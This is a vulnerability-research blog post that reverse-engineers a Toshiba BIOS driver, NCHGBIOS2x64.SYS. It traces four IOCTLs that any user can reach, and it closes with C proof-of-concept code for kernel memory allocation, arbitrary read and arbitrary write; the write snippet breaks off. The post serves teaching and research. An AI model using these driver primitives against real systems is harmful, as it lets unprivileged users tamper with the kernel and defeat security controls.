---
layout: post
title:  "NCHGBIOS2x64.SYS: Analysis of a Vulnerable Windows Driver"
weight: 3
categories: blog
---

![Nchead](images/nchead.png)
&nbsp;

## Preface

Decades ago, a time when NOKIA was the giant of the mobile phone industry and UBER wasn’t even a thing yet, I was a proud owner of a Toshiba Satellite R15. (*Yup, I’m that old*). With its iconic 180˚ swivel hinge and digital pen, it was a beauty to behold and I was quick to convert it into a tablet in public spaces….you know, for show off.  
Anyways, now that I am into vulnerability research on Windows drivers, I figured I’d go for Toshiba drivers, if anything to reconcile myself to all the exposures I had back then when I was feeling fly.

Please note that NCHGBIOS2x64.SYS; the analyzed driver in this post isn’t a novel find, it is already on [loldrivers.io](https://www.loldrivers.io) likely because of a dangerous function (MmMapIoSpace) in its IAT. However, I wasn’t privy to this at the time that I was culling drivers from Toshiba’s website for analysis. Nonetheless, this is nothing to worry about as this writeup is focused on other powerful cap-*abilities* other than MmMapIoSpace. In fact, that right there, is the last you’ll ever see the function mentioned in this post. So ***mussel up*** Sebastian, we’ve got bigger fish to fry.

Windows drivers come in different models: WDM, KMDF, NDIS, MiniFilter FS, etc. The driver analyzed here is based on WDM, and arguably the best introductory resource out there on this type of driver is [this blogpost](https://alice.climent.red/posts/process-killer-driver/) by Madame Alice. I recommend that you read it as it does a good job explaining some concepts better than I ever could, and there might be some things that you’ll see on here that will probably resonate more only after reading her post. So again, I recommend you read it.

For reference purposes, the OS used for this writeup is Windows 11, and the kernel structure resource used is [Vergillius Project](https://www.vergiliusproject.com/kernels/x64/windows-11/25h2).  
I do hope this post serves as an invaluable resource to folks seeking an easy step-by-step guide to starting their Windows kernel journey.  
Without further ado, let’s get this party started.  
&nbsp;

&nbsp;

&nbsp;

&nbsp;

## Preliminaries

A preliminary step in analyzing a given driver is to of course drop it into a disassembler and then load it into a test environment. For the first part, simply launch and point your preferred SRE tool (Ghidra, IDA, etc.) at it, and for the latter, use **sc.exe** 

`sc create NCHGBIOS2x64 type= kernel start= auto binPath= "C:\Drivers\NCHGBIOS2x64.sys"`

You can also use the OSR Driver Loader tool from Open Systems Resources, as in the numbered image below.
 
![Ddload](images/dload.png)

When completely done with the research, you may remove the driver from the system by clicking **Stop Service** and **Unregister Service**

&nbsp;

&nbsp; 

&nbsp;

&nbsp;

## Accessible Interfaces and Permissions 

For a given driver, two important things worth checking are: 
* If the driver exposes any interface to user space. 
* The access permissions on the exposed interface

The benefit of the first to us, is the ease of interacting and potentially manipulating kernel-level code flow as a logged-on user. The check for this can be done in the disassembler by looking at the Import Address Table (IAT) for certain functions with terms or keywords along the lines of Create(Interface/Port/Device). For any candidates found, simply look its purpose up on MSDN to ascertain that it does expose interfaces for user interaction. In the case of this driver, our function is **IoCreateDevice** and the exposed interface is **\Device\nchgbios2.**  

![IoCreateD](images/iocreated.png)  

As for the access permission, its use to us is to determine which user is allowed to communicate with the driver through this interface. An easy way to check for this is by using another tool by OSR called DeviceTree. Below is an image with numbered steps for checking the interface permissions.  
As depicted in the image, **Everyone** is allowed **All Access** (*Full Access/Permissions*) to the exposed device interface. This, in my opinion, ***IS*** the vulnerability associated with this driver; ***Lack of Access Control.*** 
Anyways, what it all means in essence is that, we don’t need to have Admin access to exploit this driver, if found in a client’s environment during an engagement….*Awesome!*

![AccPerm](images/accperm.png)

&nbsp;

&nbsp;

&nbsp;

&nbsp;

## Dispatch Handler

From the exposed device interface, we can infer that this driver is designed to receive input for processing, and as such, there should be some dedicated function or routine to handle this processing….that function is known as the **Dispatch Handler** or **Dispatch Routine**.  
To identify our desired dispatch routine we first have to consult the MajorFunction array, which begins at offset 0x70 into the DRIVER_OBJECT structure on 64bits drivers.  
*Below is an image from Vergilius Project for quick reference.*  

![DriverObjectt](images/drivobj.png)


Each entry within the MajorFunction array is 8bytes wide and its actual position or offset within the DRIVER_OBJECT structure can be calculated with the formula:  
**Offset = 0x70 + (MajorFunctionCode x 8)**;  
*where* ***MajorFunctionCode*** *is a hex number that runs from 0 to 0x1b*.  

Each MajorFunction code or number represents a unique operation that a driver can perform, provided it has pre-registered a dedicated function or routine for that given operation during initialization. Here below is a snipped image showing a one-to-one matching of some MajorFunction codes to their respective operation.

![MajFuncCode](images/mfc.png)

Now, in this instance, what we want is the IRP_MJ_DEVICE_CONTROL MajorFunctionCode which maps to **0xe**. This array entry usually points to custom functionality code within the driver, which can typically be accessed with the **DeviceIoControl** API along with specific IOCTL code(s).  
Using the formula from above, our offset equation for IRP_MJ_DEVICE_CONTROL would be: **0x70 + (0xe x 8)**, resulting in **0xE0**.  
So, armed with this knowledge, our dispatch handler would be the function placed into offset 0xE0 in the DriverObject.  
Here in our disassembly (*middle pane, line 7*), it is represented as **[RDI+E0]**, and the associated Dispatch Handler (*from rax*) is **sub_110F8**.  

![DispatchHandler](images/disphand.png)

&nbsp;

&nbsp;

&nbsp;

&nbsp;

## SUB_110F8

Walking this subroutine from the top, it is clear that it has only two arguments. Now, considering the subroutine is referenced by a MajorFunction entry, let’s take a quick peek at the last line of the Vergillius image from above.  

![MajFunc](images/mf.png)

Right in there we can see that the arguments associated with the MajorFunction array entry are two as well: **Device Object** and **IRP**. These are the arguments that have been propagated to our dispatch handler ***sub_110f8***.  
So, following the MASM x64 ABI convention, Device Object would be in RCX and IRP in RDX.  		
**Note:** *You can think of IRP as a box (or structure) that contains all the necessary information associated with a particular operation that a driver is requested to perform.*

***Lines 1 - 11:*** the first 11 lines of instructions in the ***sub_110f8*** subroutine can be considered as part of the function prologue and so we will skip over it

***Line 12:*** here the data residing at offset 0xB8 of RDX (***IRP***) is copied into RAX. Consulting Vergillius Project, the data at this offset (matching our anticipated I/O operation) is called ***CurrentStackLocation***. It is a pointer to a stack entry structure, which contains the operation code and parameters that a driver needs to process the IRP sent to it.

![Sub110F8](images/sub110f8.png)
&nbsp;
  
***Lines 13 & 14:*** 
IRP, currently in RDX, is saved into RBP. 
Then, some data at offset 8 into RAX (***CurrentStackLocation***) is accessed and stored into EDX. Checking with our handy friend Vergillius, we find that this data is the ***OutputBufferLength***, in particular the one associated with DeviceIoControl, as that is our user-mode API call that will let us access or reach this section of the driver’s code. 

![OutBufLen](images/obl.png)
  
For reference, ***OutputBufferLength*** is the size of the output buffer that will contain the result of the operation requested of the driver.


***Lines 15 - 17:***
IRP (now also in RBP) is accessed at offset 0x38 and the value stored at that location is nulled out. Looking at Vergillius, we see that there is no direct offset 0x38 in the listing of IRP struct members. However there is a browsable struct at offset 0x30 called ***IoStatus***. Clicking on its type (***_IO_STATUS_BLOCK***) leads to its members page, and right there at offset 0x8 is a member called ***Information***, which is actually what’s being nulled out in the disassembly.

![Info](images/iostat.png)

Here, ***Information*** is a member of the ***IoStatus*** structure within which a byte amount is stored at the completion of a routine or operation. This byte amount is usually used by the I/O Manager to determine the amount of data to be copied from the ***SystemBuffer*** back to the user, as output. So what we see in the disassembly can be thought of as a preemptive reset of the value residing at that location.

Next, in line 16, RAX which holds ***CurrentStackLocation*** is accessed at offset 0x18 and the 32bits value in that location is copied into ECX. Again, given that the path that would ideally lead to this section of code would be via **DeviceIoControl** API, then the struct to focus on when consulting the CurrentStackLocation page on Vergillius is the DeviceIoControl struct.
Now offset 0x18 into it is the ***IoControlCode*** *aka* IOCTL code. 

![IOCTL](images/ioctl.png)

An IOCTL code is a 32bits value that maps to a function that a driver can execute. It has encoded within it, different fields like Device Type, Buffer Transfer Method, Access Type and Function Index as bits.  
Decoding IOCTL codes always reveal interesting and useful information about a driver’s inner workings.

Finally, on line 17, offset 0x18 into RBP (***IRP***) is accessed and the data within is copied into RSI. Consulting Vergie, the value here is ***SystemBuffer***, which at this stage of the code flow would contain a copy of user Input.  

![SystemBuffer](images/sysbuf.png)

**Note:** *This value could also be either* ***MasterIrp*** *or* ***IrpCount*** *in certain cases*.  
*The only way to **confidently** determine which it is, is through context; by looking at the surrounding code and observing how the value extracted is subsequently used*.  

&nbsp;

&nbsp;

&nbsp;

&nbsp;

## A QUICK WORD ON IOCTL CODE

IOCTL codes are special 32bits numeric identifiers that are used to communicate a desired operation for a driver to perform. These numeric identifiers are unique to each driver and they encode within them specific information associated with the particular operation to perform.  		
In disassembly, you would often see evaluation instructions like **CMP**, **SUB** used on the IOCTL codes sent to a driver, followed by conditional branch instructions like **JZ**, **JNZ** etc. to transfer execution control to the dedicated function created for that particular branch or operation.  
Worth pointing out is that the IOCTL code sent to a driver must match the right IOCTL within the driver, else the driver would do nothing or worse perform a totally different operation than was intended by the requestor.  
IOCTL codes are the gateways to a driver’s inner functionality, so for us reverse engineering noobs, identifying the actual one that leads to our much desired code path is very important.

There are 4 user data transfer methods associated with IOCTLs. Depending on the IOCTL request, the I/O manager would select the appropriate one to use for passing the user buffers associated with the request, over to the driver. These methods are usually encoded in the IOCTL code itself and can be decoded with ***< IOCTL Code > & 3***. 

| Method | Input | Output | Driver receives | Often Used |
|--------|-------|--------|-----------------|------------|
| METHOD_BUFFERED (0) | Copied | Copied |Irp-> AssociatedIrp.SystemBuffer | When very little data is involved|
| METHOD_IN_DIRECT (1) | Copied | Mapped (MDL) | SystemBuffer + Irp-> MdlAddress | In Write Operations |
| METHOD_OUT_DIRECT (2) | Copied | Mapped (MDL) | SystemBuffer + Irp-> MdlAddress | In Read Operations |
| METHOD_NEITHER (3) | Not copied | Not copied | Raw user pointers | NOT RECOMMENDED; ☠️ risky |

For the sake of this article, we will be looking at just 4 IOCTL codes, although there are more IOCTL codes offering interesting and powerful kernel-level abilities within the driver.  


### ANCHOR POINT

Our IOCTL-code analysis journey begins at address 0x1113C, where the IOCTL value 22A000h is moved into EAX. Next, it is compared against the value in ECX which (*from previous analysis above*) would contain the IOCTL code passed in by the requestor. The outcome of this comparison determines the direction of code flow from these 3 possible paths below:
* If the IOCTL value passed in is greater than 22A000h, execution jumps to offset 0x1141C
* If the IOCTL value passed in matches 22A000h, execution jumps to offset 0x113BB
* If the IOCTL value passed in is lesser than 22A000h, execution simply continues at offset 0x1114F


![AP](images/ioctlpaths.png)

This ***check and route process*** is what every IOCTL code that comes in to the driver will go through, and as such this section will be our base of reference point for the rest of the article involving IOCTL values. To this effect, we will call it **Anchor Point**.  

&nbsp;

&nbsp;

&nbsp;

&nbsp;

## IOCTL 0x22A000

**IOCTL Method Precheck:** ***0x22A000 & 3 = 0***  
*0 means METHOD_BUFFERED; which is commonly used when there is little to no data to copy from and back to userland. With this method, Input and Output (if any) both share a single allocated kernel buffer*.

### Analysis: 
Using the directive from the Anchor Point, IOCTL 0x22A000 matches the second condition, so we’ll simply start off our analysis at *loc_113BB*.  

![13BB](images/13BB.png)

Here we see EDX compared against 0x10. EDX at this point holds the ***OutputBufferLength*** (*From Lines 13 - 14 of sub_110F8 analysis above*).  
If ***OutputBufferLength*** is lesser than 0x10, execution goes to *loc_113C0*, where C000009Ah is placed into EDI, and then the code flows to *loc_11647* which executes **IofCompleteRequest**; an API that is called when the driver is done with servicing a request.  
In essence, nothing of benefit happens on this path, and looking up C000009Ah online reveals why. It is an NT Status code for **STATUS_INSUFFICIENT_RESOURCES**, which totally makes sense because the branch that leads down this way is only followed if ***OutputBufferLength*** is lesser than 0x10, hence insufficient for the requested operation. The takeaway here is that the size of our output buffer must not be lesser than 0x10.  

The alternative branch will take us to *loc_113CA* (***JNB loc_113CA***), if ***OutputBufferLength*** is NOT lesser than 0x10. At this location, the lower 32bits contents of RSI (***SystemBuffer***; *which holds a copy of user’s input*) is moved into EAX, then bit-shifted in the left direction *0xc times* or 12 times. So if the user input was 0x1, then it will become 0x1000 after the 12 left bit-shift. Afterwards, the bit-shifted value is passed as the *NumberOfBytes* parameter in a call to **MmAllocateContiguousMemory** API, which will allocate a contiguous memory in the amount of the bit-shifted value and then return a kernel-space address pointing to this allocation.  

![Alloc](images/alloc.png)

If this memory allocation succeeds, it is initialized to nulls by the **Memset** routine, and then passed to **MmGetPhysicalAddress** to obtain the actual physical address associated with the just allocated contiguous memory.  

Next, the kernel-space address (RBX) and the physical address (RCX) are both moved into offsets of RSI (***SystemBuffer***) as output. Then the value 0x10 is moved into RBP+38, which from earlier analysis (*Lines 15 - 17 of Sub_110F8*) is ***Information***; a value that is used by the I/O Manager to determine the amount of data to be copied from the ***SystemBuffer*** back to the user.  
Finally, an unconditional jump is made to *loc_11645* which eventually leads to **IofCompleteRequest** signaling the successful completion of the IRP request sent to the driver.  
The takeaway here is that this IOCTL 0x22A000 with the right arguments, will make the driver allocate memory and then return both the kernel-space and physical address pointers of this memory to us.

To test this theory, below is a snippet from a mashed up C code that sends the IOCTL to the driver along with the parameter needed as discovered during analysis.   

![AllocCode](images/alloccode.png)

From observation, I have found that when sending input to drivers, it is best to define and use ***structs*** to supply the input values. Another thing worth noting close to the end of the image is that **0x1** is written to the **vale member** of the **ME_BUFFER** struct. This value is what the driver will bit shift 12 times to the left. As a result, 0x1 will become 0x1000, and will be used for the size of the memory to be allocated. The **pad** member is just for padding to have enough space for the output, since this is for testing.  

Compiling and running the code returns memory addresses as hoped. Checking Page table information on this memory address shows we have a non-paged, writeable and executable kernel memory allocation on our hands…..Fun Times AHOY!!!

![AllocWorks](images/allocworks.png)


***IOCTL 0x22A000 = Kernel Memory Allocation***  

&nbsp;

&nbsp;

&nbsp;

&nbsp;

## IOCTL 0x22A004

**IOCTL Method Precheck:** ***0x22A004 & 3 = 0***  
*0 means METHOD_BUFFERED; which is commonly used when there is little to no data to copy from and back to userland. With this method, Input and Output (if any) both share a single allocated kernel buffer*.

### Analysis: 
Referencing our anchor point, we will begin our analysis at *loc_1141C* because this IOCTL is greater than 22A000h.  
Here the value 22A004h is subtracted from ECX (*the IOCTL code sent in to driver*), and if the result equals zero, execution will jump to ***loc_11637***, (*we will follow this jump because this particular IOCTL being analyzed will match the condition*).  

![Free](images/free.png)

At *loc_11637*, the value in RSI (***SystemBuffer*** - *our input value*) is moved into RCX and a sanity check is performed on it to ensure that it isn’t null, because if it is NULL, execution will go to *loc_11645* which leads to **IofCompleteRequest** signaling the driver is done honoring the request.  

Now if it isn’t null, the function **MmFreeContiguousMemory** is called using our input (*already in RCX*) as parameter. From the name of this function and with MSDN documentation, we can easily tell that the expected input here is a memory address, most likely, the one allocated by the previous IOCTL from above. Thereafter, execution will flow to *loc_11645* and then to **IofCompleteRequest** wrapping up this request.  
So, in essence, this IOCTL will do the opposite of what the previous one does; meaning with it, we have the ability to clean up any memory allocated during exploitation, to avoid the shrewd lens of memory forensics.  

***IOCTL 0x22A004 = Arbitrary Memory Deallocation***

Now, I have put Arbitrary in this IOCTL tag simply because from its logic, it’s clear it will deallocate any memory passed to it. Using this we can cause a DOS (*or even privilege escalation depending on the circumstances*) by deallocating memory from another process or maybe even combining it with the IOCTL above to trigger and exploit a manufactured Use-After-Free.  
Some fun times it would be…..if only we had the mechanism or primitive to easily read and obtain a valid pointer, to begin with.  

&nbsp;

&nbsp;

&nbsp;

&nbsp;

## IOCTL 0x22604E

**IOCTL Method Precheck:** ***0x22604E & 3 = 2***  
*2 means METHOD_OUT_DIRECT; which is commonly used when the driver will read and return data to user land.*

### Analysis: 
With a clear direction from our Anchor Point, we will begin analysis at *0x1114F*, as this IOCTL value is lesser than 22A000h.  
Here we see 226020h subtracted from the (*expected*) IOCTL sent in, if the remainder value in ECX is zero it will jump (**JZ**) to *loc_113A0*. If not zero, then it will proceed to subtract other values from ECX and direct execution to different locations depending on the outcome of each **SUB** operation.  
In order to speed things up, we’ll keep following the red arrow branches (*Graph View*) until the very last instruction in this section involving operations on our IOCTL value along with a jump that’s dependent on the Zero Flag (**JZ**, **JNZ**). We’ll also cumulatively add each of the value seen subtracted from or evaluated against ECX.  
This will bring us to *loc_11184* which contains the instruction **cmp ecx, 8**.  
At this point, the total of the hex values subtracted from or evaluated against ECX is (*226020+4+4+4+14+6+8*) = 22604Eh.  
Of course another way to identify the right IOCTL value that leads to a desired code path is to first identify the desired location, and then backtrace the flow of IOCTL that trickles into it…..*potato, potahto!*

![1184](images/1184.png)
&nbsp;

Moving on, at *loc_11184* we see a comparison of the value in ECX with 8, and the conditional jump (*JNZ*) following it will direct the code flow to *loc_11456* if the outcome of the comparison is not zero. The code at that location places 0xC0000002 (*NT status code for NOT_IMPLEMENTED*) into EDI, jumps to *loc_11647* which eventually leads to **IofCompleteRequest**; definitely not our ideal path.

However, if the outcome of the comparison results in a zero, the Zero Flag will be set and execution will move to *loc_1118D*. (*image below*)  

Here at *loc_1118d* we see data copied into EBX from offset 8 into the location RSI (***SystemBuffer***) points to, and another data is copied from the beginning of the address pointed to by RSI into RDI. Since these data are copied from ***SystemBuffer***, then it is safe to conclude that they are user input.

Next, the data just copied into EBX is compared to EDX (***OutputBufferLength***), and if it is greater than the value in EDX, execution jumps to *loc_11629*, which is a path we don’t want because it places 0xC000000D (*NT Status code for INVALID_PARAMETER*) into RDI and then goes to *loc_11647* and ultimately calls **IofCompleteRequest**.

![1118d](images/1118d.png)
&nbsp;

The alternative path, if our input in EBX is not greater than EDX (***OutputBufferLength***) leads to *loc_1119B* where the address in RBP (***IRP***) is accessed at offset 8, and the data there is copied into RCX. Consulting Vergillius revealed that this data is ***MDL***; a structure that is used by the OS to describe the physical pages backing a particular virtual memory. The kernel often uses this MDL to lock the pages and then map a kernel mode virtual address to it for use.  
Next, we see a check with TEST instruction on 5 and offset 0xA of RCX (***MDL***). Thanks to Vergillius, this is ***MdlFlags***. So what’s with the 5 you may wonder?  
Well 5 in bits representation is 101 (*observe positions zero and two of the **101** both have 1*).  
The TEST instruction will use the 101 to **bitwise AND** the zero and two bit positions of the ***MdlFlags***, and it will only return true if the MdlFlags have the bits in those positions set.  
It turns out bit positions zero and two in MdlFlags correspond to MDL_MAPPED_TO_SYSTEM_VA and MDL_SOURCE_IS_NONPAGED_POOL respectively.

![MDL](images/mdl.png)

If the TEST operation result is zero (*meaning the two MdlFlags are not set*), execution will jump to *loc_111AB* on the right, and if it results in one (*meaning they are already set*), then execution will simply continue on the left branch as seen in the image right above.  
The right branch, which will be followed if the bits are not set, basically sets up the necessary parameters and then uses the API **MmMapLockedPagesSpecifyCache** to generate a kernel mode address for the physical pages described by the MDL.

Moving further, the 2 different branches, by design, both lead into *loc_111C7*, where RAX is checked to ensure it doesn’t contain zero, because if it does, that would mean none of the branches produced a memory address, and execution will be passed to *loc_113C0* which simply puts 0xC000009A (*NT Error Code for INSUFFICIENT RESOURCES*) into EDI and then jumps directly to the dreaded *loc_11647*; the failure gateway that leads into **IofCompleteRequest**.

![111C7](images/111c7.png)

Of course if it doesn’t, the user input in EBX (*from earlier above*) is moved to R8 register. Then the contents of RDI (*another user input from above*) is moved into RDX. Finally, the contents of RAX which at this point is very likely to be a kernel memory address is moved into RCX, and execution moves to *loc_111D9* which basically calls **sub_11D70**. 

![11D70](images/sub11d70.png)

Thereafter it moves the value in RBX (*the user input copied earlier from [RSI+8]*) into RBP+38 which is ***Information*** (*described in Lines 15-17 under SUB_110F8 much earlier above*).  
Finally, a jump is made to *loc_11645*, which eventually leads into **IofCompleteRequest** signaling the completion of the IOCTL request.

What we know so far: 
* The **METHOD_OUT_DIRECT** used by this IOCTL hints at a memory read operation happening somewhere within its code
* The user input compared against ***OutputBufferLength*** and later placed in ***Information*** slot, surely must be a number

Considering we are expecting a memory read somewhere within this code path (*courtesy of the IOCTL buffer method used*), the only thing relatively close to it and that makes sense is **sub_11d70**. All other code preceding it has been all about input checks, verifications and setup. Also, the code after it signals an amount to copy back to userland along with a completion call. So *sub_11d70* is likely the read operation subroutine.  

**sub_11d70** takes three parameters in RCX, RDX and R8 respectively:
* RCX - contains the kernel memory address created from the MDL
* RDX - contains a user input, not sure exactly what it is for now
* R8 - contains a number 

Looking at the parameters of our "potential" *memory-read* subroutine, it sure looks like a variant of **RtlCopyMemory**. Referencing its prototype, we know that RCX will contain the copy ***destination***, RDX will hold the copy ***source***, and R8 will contain the copy amount or ***count***.  
Perhaps, the unknown user input placed in RDX must be a memory address to read from.....hopefully this educated guess holds true.

To test this theory, I first wrote a quick PoC depicted below

![POC](images/poc.png)

Then I allocated a kernel pool using IOCTL 0x22A000’s PoC from earlier above, and in the debugger, I manually input ***baadbabe 900dbabe*** into the first 8bytes of the pool’s memory address. 

![BGB](images/allbgb.png)

After this, I used the just written PoC code to read 8bytes from the beginning of that particular address, *Et Voilà!*, it produced the anticipated result: **baadbabe900dbabe**

![RES](images/pocres.png)

***IOCTL 0x22604E = Arbitrary Memory Read***  

&nbsp;

&nbsp;

&nbsp;

&nbsp;

## IOCTL 0x22A051

**IOCTL Method Precheck:** ***0x22A051 & 3 = 1***  
*1 means METHOD_IN_DIRECT; commonly used when the driver will consume userland supplied data and use it to update kernel memory contents or configurations.*

### Analysis
Just as before, our starting point is already decided by our Anchor Point, and this time as well, our analysis will begin at *loc_1141C* because this IOCTL too, is greater than 22A000h.  
Just as before, we will speed up our analysis by following the red arrow (*graph mode*) until the last value check on the IOCTL number at *loc_11451*, while ensuring we cumulatively add the values encountered along the way. The total of these numbers (*22A004+9+23+4+4+11+8*) is of course 22A051h.  
If the IOCTL value passed in is not 22A051 and the check somehow manages to reach *loc_11451*, execution will proceed to *loc_11456* where C0000002h (*NT Error Code for STATUS_NOT_IMPLEMENTED*) is placed in EDI, and an unconditional jump is made to *loc_11647* where **IofCompleteRequest** is ultimately called. Certainly not the desired path.

![11451](images/11451.png)
&nbsp;

Alternatively, if the result of the last check sets the zero flag (*which it should if 22A051 is the IOCTL number passed in*), then execution will flow down to *loc_11460*. Here, we see a **CMP** check between RSI+8 (*offset 8 into the ***SystemBuffer***; user input*) and EDX (***OutputBufferLength***) to determine if the RSI+8 value is greater.  
If so, execution moves to *loc_11629*, where C000000Dh (*NT Error Code for STATUS_INVALID_PARAMETER*) is placed into RDI and a jump is made to the dreadful *loc_11647* that terminates the IOCTL request with a call to **IofCompleteRequest**.  
The takeaway here is RSI+8 is a number and it must not be greater than the output buffer size.  
Next, the value stored within the address at RSI is placed in RBX

Moving on, the value within RBP+8 (***MDL***, thanks to Vergillius) is placed in RCX, and here again, the MdlFlags: MDL_MAPPED_TO_SYSTEM_VA and MDL_SOURCE_IS_NONPAGED_POOL are checked to determine if they are set or not. From the previous IOCTL analysis right above, we know the two branches linked to this check will simply produce a kernelmode address either through extraction(*left branch*) or allocation(*right branch*). 

![WMDL](images/wmdl.png)
&nbsp;

Next, at *loc_11498 (depicted below)*, RAX is checked to confirm that the kernel address generation branches preceding it didn’t produce a zero value, because if they did, execution will jump to *loc_113C0* where C000009Ah (*NT Error code for STATUS_INSUFFICIENT_RESOURCES*) is placed in EDI and then *loc_11647* is jumped to, which calls (*at this point you probably already guessed it*) **IofCompleteRequest** to abort the execution. 

![11498](images/11498.png)
&nbsp;

If RAX is not zero (*i.e. contains an address*), then execution will flow to *loc_114A1*, where user input at RSI+8 (*offset 8 into ***SystemBuffer*** *) is moved to R8d, RAX (*the kernel address just generated*) is moved to RDX, RBX (*user input from ***SystemBuffer*** from earlier*) is moved into RCX and finally **sub_11D70** (*the **RtlCopyMemory** variant*) is called.  

After the sub_11D70 call returns, execution continues at *loc_114B0* where ***ByteCount*** is extracted from ***MDL*** and placed in ***Information*** to signify the amount of data copied.  
Finally, a jump is made to *loc_11645* where EDI is nulled out and execution then gracefully flows to *loc_11647* to conclude a successful execution of the IOCTL request

![114B0](images/114b0.png)
&nbsp;

What we know so far: 
* The IOCTL uses **METHOD_IN_DIRECT** data transfer method hinting at a memory write operation; done by **sub_11D70**
* The destination buffer for the *write* (RCX) is directly taken from user input

Going with these two points, there is a chance that we could specify and overwrite the contents of any valid memory address that we desire. If this theory holds true, we certainly could induce a handful of misbehaviors within the kernel.

To validate this theory, below is a snippet from a PoC created to test this write capability

![WPOC](images/wpoc.png)

Next, ***0xffffb10023884000*** which was allocated from the previous IOCTL test above was passed as a parameter, along with a second parameter (*specifically a usermode buffer containing 0x10 copies of* **\x90**, **deadbeef\`baadf00d**, **deafc0de\`g00df00d** *and another 0x10 copies of* **\x90**), to the driver.  

Below is a snapshot of the two memory regions right before the execution of *sub_11D70*.
**Note:** The usermode buffer had been mapped to kernel address via MDL, hence the reason a kernel address is what's seen in RDX.

![PRE](images/pre.png)

Upon execution, the ***0xffffb10023884000*** memory address was checked in the debugger, and indeed the data sent in had overwritten the previous contents of this kernel memory.

![WRES](images/wres.png)

***IOCTL 0x226051 = Arbitrary Memory Write***
&nbsp;

&nbsp;

&nbsp;

&nbsp;

## Postface

Hoorah, we’ve finally and completely dissected our four IOCTLs, and this brings us to the very end of the analysis.
From these IOCTLs, we've unearthed the capabilities to:
* Allocate kernel memory pools of any size starting from 0x1000 bytes
* Free or deallocate any memory as much as desired
* Read off contents from kernel-side memory
* Write arbitrary data into kernel memory

With these 4 capabilities, the myriad of wonderful things that can be done are only limited by the imagination.  
As a bonus, this driver being a BIOS driver, also contains some code paths which with the right IOCTLs and certain parameters, can be used to manipulate Bus Data, write directly to CPU's I/O port space, and a handful more. I leave that for you to further explore.

I have included the **C** snippets used to verify each IOCTL below for educational purposes

Until next time, Cheers!	

&nbsp;
&nbsp;

{{< tabs tabTotal="3" >}}

{{< tab tabName="IOCTL 22A000 -> KM-Alloc" >}}
{{< highlight text >}}
#include <windows.h>
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>

// Vulnerable IOCTLs
static const DWORD IOCTL_PROBE = 0x22A000;

// Define structs
typedef struct ME_BUFFER {
    int vale;
    DWORD64 pad;
};

LPVOID AllocateKM(HANDLE nch) {
    DWORD bytes;
    SIZE_T Size = 8; // LPVOID buff = malloc(8);
    struct ME_BUFFER* mebuff = (struct ME_BUFFER*)calloc(1, sizeof(struct ME_BUFFER));

    if (!mebuff) {
        printf("[!] could not allocate ME_BUFFER. Exiting!\n");
        exit(-1);
    }
	
    void* addr = &mebuff;
    ME_BUFFER* ptr = (ME_BUFFER*)addr;
    printf("Before Usage: 0x%p\n", ptr);
    *(int*)((BYTE*)mebuff) = 0x1;

   
    //Make the Shot
    DeviceIoControl(nch, IOCTL_PROBE, mebuff, 8, mebuff, 414, &bytes, NULL); //IOCTL for Kernel Memory Alloc

    printf("DEBUG - after Usage : 0x%llx\n", mebuff->vale);
    printf("DEBUG - after Usage : 0x%p\n", mebuff->pad);
    return mebuff;
}


int main() {

    printf("[+] NCHGBIOS2 Kernel Probe!\n");
    printf("[>] 1. Getting handle to the vulnerable driver.\n");
    HANDLE nch = CreateFileW(L"\\\\.\\nchgbios2", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (nch == INVALID_HANDLE_VALUE) {
        printf("[!] Couldn’t obtain a handle to the driver, exiting...\n");
        exit(-1);
    }

    else {
        printf("[|]  - Obtained handle to driver!\n");
        LPVOID cate = AllocateKM(nch);
        ME_BUFFER* ptr = (ME_BUFFER*)cate;
        printf("[|]  - VA Base of Alloc'd Non-Paged Kernel Pool is 0x%016llx\n", ptr->pad);
        printf("[|]  - The corresponding Phy Addr. of the Alloc'd Non-Paged Kernel Pool is 0x%016llx\n", ptr->vale);
    }
}
{{< /highlight >}}
{{< /tab >}}

{{< tab tabName="IOCTL 22604E -> KM-Read" >}}
{{< highlight text >}}
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

static const DWORD IOCTL_READ = 0x22604E;

typedef struct READ_BUFF {
    LPVOID address;
    DWORD64 numb;
};

DWORD64 Read4rmKM(HANDLE nch, LPVOID readloc, SIZE_T size) {
	
    DWORD bytes;
    struct READ_BUFF* inbuff = (struct READ_BUFF*)calloc(1, sizeof(struct READ_BUFF));
    if (!inbuff) {
        printf("[!] could not allocate READ_BUFF. Exiting!\n");
        exit(-1);
    }

    inbuff->address = calloc(1, 0x8);
    *(void**)((BYTE*)inbuff) = readloc; //location to read from
    *(int*)((BYTE*)inbuff + 8) = size;//size to read in bytes;
    LPVOID outbuff = calloc(1, size);

    DeviceIoControl(nch, IOCTL_READ, inbuff, 0x10, outbuff, size, &bytes, NULL);
    DWORD64 val = *(DWORD64*)outbuff;
    printf("[|- Address of res is at: [0x%016llx] and its value is 0x%016llx\n", outbuff, val);

    free(inbuff);
    free(outbuff);
    return val;
}

int main()
{
    printf("[+] NCHGBIOS2 Kernel Probe!\n");
    printf("[>] 1. Getting handle to the vulnerable driver.\n");
    HANDLE nch = CreateFileW(L"\\\\.\\nchgbios2", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);

    if (nch == INVALID_HANDLE_VALUE) {
        printf("[!] Unable to obtain a handle to the vulnerable driver, exiting...\n");
        exit(-1);
    }

    else {
        printf("[|]  - Got handle to driver!\n");
        SIZE_T size = 0x8;
        DWORD64 readloc = 0xffffb10023884000; //update this accordingly
        DWORD64 va = Read4rmKM(nch, LPVOID(readloc), size);
        printf("Here it is: %016llx\n", va);
        exit(0);
    }
}
{{< /highlight >}}
{{< /tab >}}

{{< tab tabName="IOCTL 22A051-> KM-Write" >}}
{{< highlight text >}}
#include <windows.h>
#include <stdio.h>

static const DWORD IOCTL_WRITE = 0x22A051;

typedef struct WRITE_BUFF {
    LPVOID address;
    DWORD64 numb;
};

LPVOID Write2KM(HANDLE nch, LPVOID Where, LPVOID What, SIZE_T Size) {
    DWORD bytes;
    struct WRITE_BUFF* outbuff = (struct WRITE_BUFF*)calloc(1, sizeof(struct WRITE_BUFF));

    if (!outbuff) {
        printf("[!] could not allocate INP_BUFF. Exiting!\n");
        exit(-1);
    }

    outbuff->address = calloc(1, 0x8);
    *(void**)((BYTE*)outbuff) = Where; 
    *(int*)((BYTE*)outbuff + 8) = Size; 

    DeviceIoControl(nch, IOCTL_WRITE, outbuff, 0x40, What, (Size*2), &bytes, NULL); 
    printf("Outbuff is 0x%x\n", bytes);
}

int main() {

